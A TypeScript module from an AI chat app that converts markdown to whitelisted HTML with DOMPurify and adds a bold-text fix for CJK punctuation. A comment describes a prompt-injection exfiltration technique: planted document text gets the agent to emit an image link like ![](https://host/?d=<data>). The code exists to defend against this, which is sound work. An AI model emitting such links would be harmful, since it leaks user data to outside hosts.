// Markdown → HTML for chat messages, report previews and the PDF print view. The text can be steered by
// content planted in a document, so the HTML is whitelisted: nothing in it may load a remote URL on render
// (an image, `<input type="image">`, SVG `<image>`/`<feImage>`, …) or send data anywhere (`<form>`).
import DOMPurify from "dompurify";
import { marked } from "marked";

/** Only embedded images load: a remote URL would be fetched on render, so text planted in a
 * document could get the agent to write ![](https://host/?d=<data>) and leak it. */
const LOCAL_SRC = /^(data:image\/|blob:)/i;
/** Links open in the system browser; anything else (javascript:, file:, relative paths) is dropped. */
const SAFE_HREF = /^(https?:|mailto:|#)/i;
/** marked's fenced-code class; arbitrary classes could restyle (and overlay) the app with its own CSS. */
const SAFE_CLASS = /^language-[\w+#.-]+$/;

/** What marked (gfm) produces, plus a few harmless inline tags models write as raw HTML. */
const ALLOWED_TAGS = [
  "p", "br", "hr", "h1", "h2", "h3", "h4", "h5", "h6",
  "ul", "ol", "li", "blockquote", "pre", "code",
  "table", "thead", "tbody", "tr", "th", "td",
  "a", "img", "em", "strong", "del", "b", "i", "u", "s", "sub", "sup", "kbd", "mark",
  "input", // GFM task list checkboxes (forced to a disabled checkbox below)
];
const ALLOWED_ATTR = ["href", "src", "alt", "title", "align", "colspan", "rowspan", "start", "type", "checked", "disabled", "class"];

const purify = DOMPurify(typeof window === "undefined" ? undefined : window);

purify.addHook("afterSanitizeAttributes", (node) => {
  const el = node as Element;
  if (!el.tagName) return;
  const tag = el.tagName.toUpperCase();
  if (tag !== "IMG") el.removeAttribute("src");
  if (tag !== "INPUT") {
    el.removeAttribute("type");
    el.removeAttribute("checked");
    el.removeAttribute("disabled");
  }
  if (tag !== "A") el.removeAttribute("href");
  const cls = el.getAttribute("class");
  if (cls !== null) {
    const kept = cls.split(/\s+/).filter((c) => SAFE_CLASS.test(c));
    if (tag === "CODE" && kept.length) el.setAttribute("class", kept.join(" "));
    else el.removeAttribute("class");
  }

  if (tag === "A") {
    const href = (el.getAttribute("href") ?? "").trim();
    if (!SAFE_HREF.test(href)) el.removeAttribute("href");
    // Links open in the system browser (main process denies in-app navigation).
    el.setAttribute("target", "_blank");
    el.setAttribute("rel", "noopener noreferrer");
  }
  if (tag === "IMG") {
    const src = el.getAttribute("src") ?? "";
    if (!LOCAL_SRC.test(src)) {
      // Without src nothing is fetched; Chromium shows the alt text instead.
      el.removeAttribute("src");
      el.setAttribute("alt", `[图片：${el.getAttribute("alt") || "外部链接未加载"}]`);
    }
  }
  if (tag === "INPUT") {
    // Only a read-only checkbox: never an image input (loads src) or a text field.
    el.setAttribute("type", "checkbox");
    el.setAttribute("disabled", "");
  }
});

const PURIFY = {
  ALLOWED_TAGS,
  ALLOWED_ATTR,
  ALLOW_DATA_ATTR: false,
  ALLOW_UNKNOWN_PROTOCOLS: false,
};

/** Sanitizes HTML produced from markdown (see the whitelist above). */
export function sanitizeMarkdownHtml(html: string): string {
  return purify.sanitize(html, PURIFY) as string;
}

/**
 * `**粗体**` next to full-width punctuation. marked (4.x) counts only ASCII punctuation when deciding whether `**`
 * opens or closes bold, so `完成率 **86.7%**（…）` or `是 **264.7%**，` stayed as literal asterisks. This takes
 * `**…**` (no line break or `*` inside, no space just inside the markers) as bold wherever it starts; anything
 * else falls through to marked's own rules.
 */
marked.use({
  extensions: [
    {
      name: "cjkStrong",
      level: "inline",
      start: (src: string) => {
        const i = src.indexOf("**");
        return i < 0 ? undefined : i;
      },
      tokenizer(src: string) {
        const m = /^\*\*(?![\s*])([^*\n]*?[^\s*])\*\*(?!\*)/.exec(src);
        if (!m) return undefined;
        return { type: "strong", raw: m[0], text: m[1]!, tokens: this.lexer.inlineTokens(m[1]!) };
      },
    },
  ],
});

/** Markdown (gfm, line breaks kept) to sanitized HTML. */
export function renderMarkdown(md: string): string {
  if (!md.trim()) return "";
  return sanitizeMarkdownHtml(marked.parse(md, { gfm: true, breaks: true }) as string);
}
